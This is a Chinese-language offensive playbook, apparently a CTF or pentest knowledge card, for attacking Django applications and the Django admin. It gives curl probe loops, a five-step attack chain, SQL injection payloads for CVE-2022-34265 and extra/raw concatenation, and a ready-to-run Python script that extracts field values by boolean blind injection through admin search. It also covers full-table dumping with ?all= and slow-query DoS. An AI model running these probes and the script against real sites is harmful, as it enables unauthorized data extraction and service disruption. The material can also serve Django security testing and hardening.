---
title: Django ORM 与 admin 注入面
categories: ["web"]
topics: ["django", "orm", "admin", "queryset", "sqli"]
signals: ["csrfmiddlewaretoken", "/admin/ 登录页", "Cannot resolve keyword", "?q= 搜索参数", "X-Frame-Options: DENY"]
load_when: "目标为 Django 应用或自带 admin；出现 /admin/ 登录页、?q= 与 ?o= 参数、FieldError 报错、或需要从 ORM 查询参数做布尔盲注与字段枚举时加载"
---

> **适用版本**：Django 3.2 LTS / 4.2 LTS / 5.0–5.2（admin 源码以 stable/5.2.x 为准）
> **最后更新**：2026-12-06
> **覆盖**：`extra`/`raw`/`RawSQL` 拼接、查找键注入、JSONField lookup、admin `search_fields` 前缀、changelist 过滤与 `?e=1` oracle、`get_queryset` 越权
> **参考**：Django 官方源码与文档、NVD 记录，见文末「参考来源」

**目录**

- 识别与 Triage
- 核心知识点
- 攻击链与解题流程
- 常见变体与绕过
- 工具与脚本模板
- 易错点与验证
- 进阶方向
- 参考来源

## 识别与 Triage

Django 的注入面几乎全部长在「查询参数名」上：值会被参数化，键不会。所以先找哪个参数被当成字段名/查找名/排序名，再谈注入。

第一信号清单：`/admin/login/?next=/admin/` 可访问且页面含 `csrfmiddlewaretoken`；`Set-Cookie: csrftoken=...` 与 `sessionid=...` 并存；403 页文案 `CSRF verification failed. Request aborted.`；changelist URL 带 `?q=`、`?o=`、`?all=`、`?e=1`；500 或错误响应里出现 `Cannot resolve keyword 'xxx' into field. Choices are: ...`；URL 参数名里直接带 `__`（`?status__startswith=a`）。

```bash
# admin 是否存在（区分 200/302/404）
curl -s -o /dev/null -w 'admin:%{http_code}\n' https://t.example.com/admin/
curl -s https://t.example.com/admin/login/ | grep -o 'csrfmiddlewaretoken' | head -1
# cookie 名与 CSRF 约束
curl -s -D - -o /dev/null https://t.example.com/admin/ | grep -i 'set-cookie'
# 查找键注入的探测：字段/查找名不存在时的响应差异
for q in '?q=a' '?q=%5Ea' '?q=%40a' '?id=1' '?id__startswith=1' '?nope=1'; do
  printf '%-22s ' "$q"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://t.example.com/admin/auth/user/$q"; done
# 排序与全量导出
curl -s -o /dev/null -w 'all:%{http_code} %{size_download}\n' 'https://t.example.com/admin/auth/user/?all='
curl -s -o /dev/null -w 'o:%{http_code}\n' 'https://t.example.com/admin/auth/user/?o=1'
```

「现象→推断」：

| 现象 | 推断 |
| --- | --- |
| `?q=` 搜索结果随 payload 变化行数 | `search_fields` 生效，可做布尔盲注 |
| `?id__startswith=1` 正常返回、`?id__zzz=1` 302 到 `?e=1` | 查找名被直接拼进 ORM，`db_column`/关系名可枚举 |
| `?e=1` 单独访问渲染 "Database error" | 该 admin 曾捕获查询异常，异常路径可当 oracle |
| `?all=` 返回行数远超 `list_per_page` | `list_max_show_all`（默认 200）内可一次导出 |
| `?o=0.1` 改变排序 | `list_display` 下标可控，能推断列顺序 |
| 500 里出现 `Cannot resolve keyword` | 字段名 oracle，异常未被兜住 |
| `？nope=1` 直接 302 到 `?e=1` | 未知字段被包成 `IncorrectLookupParameters` |
| 同一 URL 匿名可读而列表页 403 | `get_queryset()` 漏行级过滤，直接换 detail URL |

## 核心知识点

### 参数化边界：值安全、键不安全

Django 生成的 SQL 里，`WHERE`、`SET` 的值都以占位符交给驱动（SQLite `?`、MySQL `%s`、Postgres `%s`），所以 `filter(name=request.GET['n'])` 不注入。注入只发生在三处：SQL 片段由字符串拼出（`extra`、`raw`、`RawSQL`）；标识符位置由可控字符串填（字段名、查找名、排序列、别名）；以及少量函数参数被当成 SQL 关键字（见下节 CVE）。

```python
# 危险：把用户值当 SQL 片段
qs.extra(where=[f"name = '{request.GET['n']}'"])          # 拼接
qs.extra(select={"total": request.GET["expr"]})           # 表达式可控
qs.raw(f"SELECT * FROM app_user WHERE name = '{name}'")   # f-string
qs.annotate(x=RawSQL(request.GET["sql"], ()))             # 片段直通
qs.extra(where=["name = %s"], params=[name])               # 正确：占位符
```

### 可控键：`Q(**{key: value})` 与 `filter(**{f: v})`

`**` 展开后键就是字段与查找路径，攻击者能写 `id__startswith`、`id__regex`、`id__in`、`id__isnull`、`profile__role`。这带来两类能力：**字段/关系枚举**（错误信息 `Cannot resolve keyword 'x' into field. Choices are: ...` 会把模型字段列全，是否回显取决于有没有兜 `FieldError`）与**布尔盲注**（`__startswith`/`__regex`/`__contains` 按真假返回不同行数，配合二分把任意字段一位位读出来）。`__in` 接受超长列表、`__regex` 在部分后端走 CPU，也是 DoS 面。

### 函数参数注入：CVE-2022-34265 与 CVE-2022-28346

| 编号 | 受影响版本 | 机制 |
| --- | --- | --- |
| CVE-2022-34265 | 3.2 < 3.2.14、4.0 < 4.0.6 | `Trunc()`/`Extract()` 的 `kind`/`lookup_name` 直接拼进 SQL，用户控 `kind="day')) OR 1=1--"` 即注入，CVSS 9.8 |
| CVE-2022-28346 | 2.2 < 2.2.28、3.2 < 3.2.13、4.0 < 4.0.4 | `QuerySet.annotate()`/`aggregate()`/`extra()` 的 `**kwargs` 键注入，特定后端（Oracle）可逃逸出标识符位置 |

两条都说明同一件事：**Django 认为「开发者自己传进来的名字」是可信的**，一旦这个名字来自请求参数，注释符与引号就进了 SQL。

### JSONField 的查找键

`JSONField` 把路径压进查找名：`data__has_key="role"`、`data__contains={"role":"admin"}`、`data__contained_by=...`、`data__role="admin"`（路径即列）。当参数名可控时，可用 `__has_key` 做键存在性 oracle，用 `__contains` 做值前缀猜测。跨数据库支持不一致（Postgres 支持最全，SQLite/Oracle 上有差异），**具体可用查找需实测**。

### admin `search_fields` 的三个前缀

`ModelAdmin.get_search_results` 里的 `construct_search(field_name)` 决定前缀语义：`"^"` → `__istartswith`（前缀匹配）、`"="` → `__iexact`（整串精确）、`"@"` → `__search`（全文，仅 Postgres 生效）；无前缀默认 `__icontains`。实现要点：按 `LOOKUP_SEP` 逐段 `opts.get_field(path_part)` 校验，`"pk"` 替换为真实主键名，**含合法 lookup 的字段名会被原样使用**。

```python
# django/contrib/admin/options.py 内的 construct_search
if field_name.startswith("^"):   return "%s__istartswith" % field_name.removeprefix("^")
elif field_name.startswith("="): return "%s__iexact" % field_name.removeprefix("=")
elif field_name.startswith("@"): return "%s__search" % field_name.removeprefix("@")
# 其余：按 LOOKUP_SEP 逐段校验，合法则原样返回
```

`?q=` 的值本身被 `smart_split` 切成词，每个词生成一个 `Q(("字段__查找", 词), ...) ` 用 `OR` 连接；被引号包住的整串走 `unescape_string_literal`。所以 `?q="a b"` 是一个词，`?q=a b` 是两个词——盲注要用单字符 + 前缀，不要带空格。

### changelist 过滤：放行规则与 oracle

`ModelAdmin.lookup_allowed(lookup, value, request)` 是 admin 的「查找名白名单」，关键行是：

```python
if not reverse_found and len(relation_parts) <= 1:
    return True          # 任意本地字段的任意 lookup 全部放行
```

也就是 `?name__regex=`、`?id__in=1,2,3`、`?created__year=2024` 都合法；只有反向关系多跳才抛 `DisallowedModelAdminLookup`。随后 `ChangeList.get_queryset()` 把剩余参数 `build_q_object_from_lookup_parameters` 后 `qs.filter(q_object)`，除 `SuspiciousOperation`/`ImproperlyConfigured` 外的任何异常都被包成 `IncorrectLookupParameters` → 302 到 `?e=1`。**「正常列表」与「302 到 ?e=1」就是天然的布尔 oracle**。

### 其他可直接利用的 admin 行为

- `show_full_result_count = True`（默认）：每次 changelist 都额外 `root_queryset.count()`，对超大表是稳定的慢查询放大器。
- `list_max_show_all = 200`、`list_per_page = 100`：`?all=` 在 `result_count <= 200` 时一次返回全部行，绕过分页限制的抓取节奏。
- `?o=`：`list_display[int(idx)]` 取列名，找不到字段且名字含 `__` 时 `get_ordering_field` 原样返回 → 排序表达式可控面。
- `get_changeform_initial_data`：`initial = dict(request.GET.items())`，字段名命中即预填表单（诱导提交、越权改外键都可能）。
- `get_queryset()` 默认无行级过滤；`has_view_permission` 有 `view` **或** `change` 即为真 → 只看不写也会整表可读。

## 攻击链与解题流程

### Step 1：确认是 Django 且进得了 admin

目的：拿到版本区间与 admin 可达性，决定是打查询参数还是打 ORM 拼接点。

```bash
curl -s -o /dev/null -w 'admin:%{http_code} login:' https://t.example.com/admin/
curl -s -o /dev/null -w '%{http_code}\n' https://t.example.com/admin/login/
curl -s https://t.example.com/admin/login/ | grep -Eo 'csrfmiddlewaretoken|admin/css/base.css|Django Administration' | sort -u
```

失败分支：

- 全 302 到登录页：admin 可达但需凭证，转口令喷/找泄露（不要在本文查 SAST 面）。
- 404：admin 改了路径（`admin.site.urls` 挂在 `/manage/`），试 `/manage/`、`/admin-panel/`。
- 200 但无 `csrfmiddlewaretoken`：可能是自研后台，退回查 `__in`/`?q=` 风格参数。

### Step 2：定位可控的查询参数名

目的：找出哪里「键」来自请求——这是 Django 注入的唯一入口。

```bash
# 常见的键可控点：详情/列表页的过滤参数
for u in '/admin/auth/user/?id__startswith=1' '/admin/auth/user/?id__zzz=1' \
         '/api/users/?ordering=-id' '/api/users/?search=ad' '/api/users/?format=api'; do
  printf '%-45s ' "$u"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://t.example.com$u"; done
# 未知字段与已知字段的响应差异（字段 oracle）
for f in id name email nope; do
  printf '%s ' "$f"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://t.example.com/admin/auth/user/?${f}__startswith=1"; done
```

失败分支：

- 所有参数都 302 到 `?e=1`：该 changelist 对未知参数零容忍，改用 `search_fields` 的 `?q=`。
- 参数被整体丢弃（响应大小恒定）：视图只读白名单，转 Step 5 找 ORM 拼接代码。
- 403 CSRF：GET 不该被拦，说明有自定义中间件，换 POST 或带上 `csrftoken`。

### Step 3：布尔盲注读字段

目的：在只能看「有/无结果」的条件下，逐位读出任意字段。

```bash
# 布尔判定：prefix 命中返回 200 且 size 大于基线；未命中 302 到 ?e=1 或 size 回落到基线
base=$(curl -s 'https://t.example.com/admin/auth/user/?q=zzzz' | wc -c)
for ch in a b c d; do
  n=$(curl -s "https://t.example.com/admin/auth/user/?q=${ch}" | wc -c)
  echo "q=$ch size=$n base=$base"
done
# 直接对字段做前缀猜测（无需登录的泄露点）
curl -s -o /dev/null -w 'hit:%{size_download}\n' 'https://t.example.com/admin/auth/user/?username__startswith=ad'
```

失败分支：

- 两种响应大小完全相同：结果被缓存或统一渲染，改用 `?o=` 排序差异做 oracle。
- 一直 302：`?q=` 也被 `IGNORED_PARAMS` 之外的校验拦，改用 `list_filter` 里的日期参数（`created__year`/`month`/`day`）。
- 命中率极低：`?q=` 分词把特殊字符吃掉，只保留字母数字，改 `?username__startswith=`。

### Step 4：滥用 admin 的导出与排序

目的：绕过分页、拿全量数据或制造可观测的慢查询。

```bash
curl -s 'https://t.example.com/admin/auth/user/?all=' -o all.html; grep -c 'field-' all.html
curl -s -o /dev/null -w 'order:%{http_code} %{time_total}\n' 'https://t.example.com/admin/auth/user/?o=1.-2'
curl -s -o /dev/null -w 'count:%{time_total}\n' 'https://t.example.com/admin/auth/user/?q=e'
curl -s 'https://t.example.com/admin/auth/user/add/?username=admin&is_superuser=1' | grep -o 'value="admin"' | head -2
```

失败分支：

- `?all=` 仍分页：`result_count > list_max_show_all`（200），改用 `?p=` 逐页抓。
- 排序无变化：`sortable_by` 收窄或 `ordering` 被固定，放弃这条链。
- 响应时间无差异：有缓存层，慢查询链不成立。

### Step 5：验证 ORM 拼接点与数据外带

目的：在找到代码级拼接（`extra`/`raw`/`RawSQL`/`Trunc`）后，把注入变成可读数据。

```bash
# 布尔式验证：真/假条件带来可区分的响应
curl -s -o /dev/null -w '%{size_download}\n' "https://t.example.com/search/?expr=(SELECT 1)"
curl -s -o /dev/null -w '%{size_download}\n' "https://t.example.com/search/?expr=(SELECT 1 WHERE 1=2)"
# 注意：报错回显与版本相关，先测 UNION 再测时间
```

失败分支：

- 两种 payload 响应一致：表达式未进 SQL，或结果被缓存，改测时间盲注。
- 直接 500 且无差异化：异常被统一兜住，改用布尔基数的行数差异。
- 时间盲注也无差异：目标库不支持对应函数（SQLite 无 `SLEEP`），换 heavy query（大表 join）。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `extra(where=[...])` 拼接 | 旧代码或第三方包 | `where` 是 SQL 片段，`params` 才是安全路径 |
| `extra(select={'x': user})` | 报表/自定义字段 | 表达式直通，`select` 的键是别名无校验 |
| `raw(f"...")` | 复杂查询回退 | 有 `params` 时才参数化，f-string 就是拼接 |
| `RawSQL(user, ())` | `annotate` 里塞表达式 | `params` 为空即完全直通 |
| `Q(**{key: v})` 键注入 | 参数名可控 | `__startswith`/`__regex`/`__in` 变布尔盲注 |
| `filter(**{f: v})` 字段枚举 | 字段名来自请求 | `Cannot resolve keyword` 会列出全部字段 |
| `Trunc`/`Extract` 参数注入 | Django < 3.2.14 / < 4.0.6 | CVE-2022-34265，`kind`/`lookup_name` 拼 SQL |
| `annotate(**{k: v})` 键注入 | Django < 3.2.13 / < 4.0.4 | CVE-2022-28346，Oracle 上可逃逸标识符 |
| admin `?q=` 前缀盲注 | 有 `search_fields` | `^`/`=`/`@` 语义不同，命中率差异大 |
| admin `?x__lookup=` 过滤 | `lookup_allowed` 放行本地字段 | 任意 lookup 可用，异常统一变 302 |
| `?e=1` 触发数据库报错页 | changelist 捕获取舍 | 响应差异即 oracle，也可判断参数是否被消费 |
| `?o=idx.-` 排序注入 | `list_display` 下标可控 | 越界静默跳过，含 `__` 的名字会原样返回 |
| `?all=` 全量导出 | `result_count <= 200` | 绕过 `list_per_page`，一次拿 200 行 |
| `?__year=`/`__month=` 日期过滤 | 配了 `date_hierarchy` | 非法日期 → `IncorrectLookupParameters` |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Python | 3.9+ | 跑盲注脚本 | 只用标准库 |
| requests | 2.31+ | 需要会话/CSRF 时可替换 urllib | 目标管理员会话必须带 cookie |
| sqlmap | 1.8+ | 已知参数点时验证 `__` 查找 | 需 `--level=3` 才探参数名 |
| curl | 7.68+ | 手工对比响应 | 用 `-w '%{size_download}'` 做 oracle |

脚本：admin `?q=` 前缀盲注，按响应大小差异逐位恢复字段值。

```python
#!/usr/bin/env python3
"""admin_blind.py — 用 changelist 的响应大小做布尔盲注。用法: python admin_blind.py <base> <list_url> <param> <known_prefix>"""
import sys, urllib.parse, urllib.request

BASE, LIST_URL, PARAM, PREFIX = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
ALPHA = "abcdefghijklmnopqrstuvwxyz0123456789@._-"

def size(url):
    try:
        with urllib.request.urlopen(url, timeout=15) as r:
            return len(r.read())
    except Exception:
        return -1

def probe(candidate):
    q = urllib.parse.urlencode({PARAM: candidate})
    return size(f"{BASE}{LIST_URL}?{q}")

base = probe("zzzzzzzz")
if base < 0:
    sys.exit("target unreachable")
print(f"[i] baseline size={base}")

known = PREFIX
for _ in range(64):
    hit = None
    for ch in ALPHA:
        s = probe(known + ch)
        if s > base:          # 命中：结果集非空，页面更大
            hit = ch
            break
    if hit is None:
        break
    known += hit
    print(f"[+] {known}")
print(f"[=] recovered: {known}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `filter(x=用户值)` 会注入 | 塞 `' OR 1=1--` 无任何变化 | 值走占位符；改测参数**名**、`extra`/`raw` 拼接点 |
| 把 `raw()` 一律当注入 | 带 `params` 的 `raw` 打不动 | 看是否 `%s` 占位 + 元组参数；只对 f-string 版下结论 |
| 误判 admin 不可达 | `/admin/` 302 就放弃 | 302 是登录跳转，跟到 `/admin/login/?next=`；再看是否改路径 |
| 把 302 到 `?e=1` 当成功 | 请求返回 302 就认为 payload 生效 | `?e=1` 是 `IncorrectLookupParameters` 的错误跳转，需对比正常 200 |
| 用响应大小当 oracle 但不设基线 | 命中/未命中都「差不多大」 | 先测 `?q=zzzz` 基线，再测已知命中项，确认差值稳定 |
| 认为 `^`/`=`/`@` 前缀是给攻击者用的 | 直接发 `?q=^adm` 无效 | 前缀写在 `search_fields` 配置里，`?q=` 的值不解释前缀 |
| 忽略 `?q=` 的分词 | 带空格 payload 无效果 | `smart_split` 按空格切词并 `OR` 连接，用单 token |
| 在 Oracle 之外套用 CVE-2022-28346 | 在 SQLite/MySQL 上打不动 | 该条根因是标识符逃逸，先确认后端；换 CVE-2022-34265 |
| 把 `get_queryset` 越权当注入 | 只想 RCE，忽略整表可读 | 直接访问 detail URL 验证行级过滤缺失 |
| 无脑 `?all=` | 行数远小于预期 | `list_max_show_all=200` 上限；`result_count` 更大时静默回退分页 |

## 进阶方向

- **`ModelAdmin` 子类审计**：读目标 repo 的 `admin.py`，看 `search_fields` 是否含关系路径（`profile__name`）、`list_display` 是否含方法名，决定盲注命中率。
- **`IncorrectLookupParameters` 的利用面**：`?e=1` 之外，`SuspiciousOperation` 被单独放行，可用来区分「参数被消费」与「参数被忽略」。
- **`autocomplete_fields` 的跨模型泄露**：autocomplete 端点按 `app_label`/`model_name`/`field_name` 取数据，权限只校验 `has_view_permission`，配错即跨表读。
- **ORM 层 DoS**：`show_full_result_count` 的全表 `COUNT`、`__in` 超长列表、`__regex` 回溯、`?o=` 触发无索引排序。
- **Django 4.x→5.x 差异**：5.0 起 `show_facets`（`ShowFacets.ALLOW`）新增 facet 计数接口，`extra()` 仍在但官方持续标注弃用，版本行为**需实测**。

## 参考来源

- Django 文档：`QuerySet.extra()` / `raw()` / `RawSQL` 的 SQL 拼接语义 —— https://docs.djangoproject.com/en/stable/ref/models/querysets/ （访问于 2026-12-06）
- Django 文档：`ModelAdmin.search_fields` 的 `^`/`=`/`@` 前缀 —— https://docs.djangoproject.com/en/stable/ref/contrib/admin/ （访问于 2026-12-06）
- Django 源码 `django/contrib/admin/options.py`（`lookup_allowed`、`construct_search`、`get_changeform_initial_data`）—— https://github.com/django/django/blob/main/django/contrib/admin/options.py （访问于 2026-12-06）
- Django 源码 `django/contrib/admin/views/main.py`（`ChangeList` 过滤、`?e=1`、`?all=`、`get_ordering`）—— https://github.com/django/django/blob/main/django/contrib/admin/views/main.py （访问于 2026-12-06）
- CVE-2022-34265：`Trunc()`/`Extract()` SQL 注入，3.2 < 3.2.14、4.0 < 4.0.6 —— https://nvd.nist.gov/vuln/detail/CVE-2022-34265 （访问于 2026-12-06）
- CVE-2022-28346：`annotate()`/`aggregate()`/`extra()` 键注入，2.2 < 2.2.28、3.2 < 3.2.13、4.0 < 4.0.4 —— https://nvd.nist.gov/vuln/detail/CVE-2022-28346 （访问于 2026-12-06）
- Django 安全发布列表（按版本查修复点）—— https://www.djangoproject.com/weblog/ （访问于 2026-12-06）
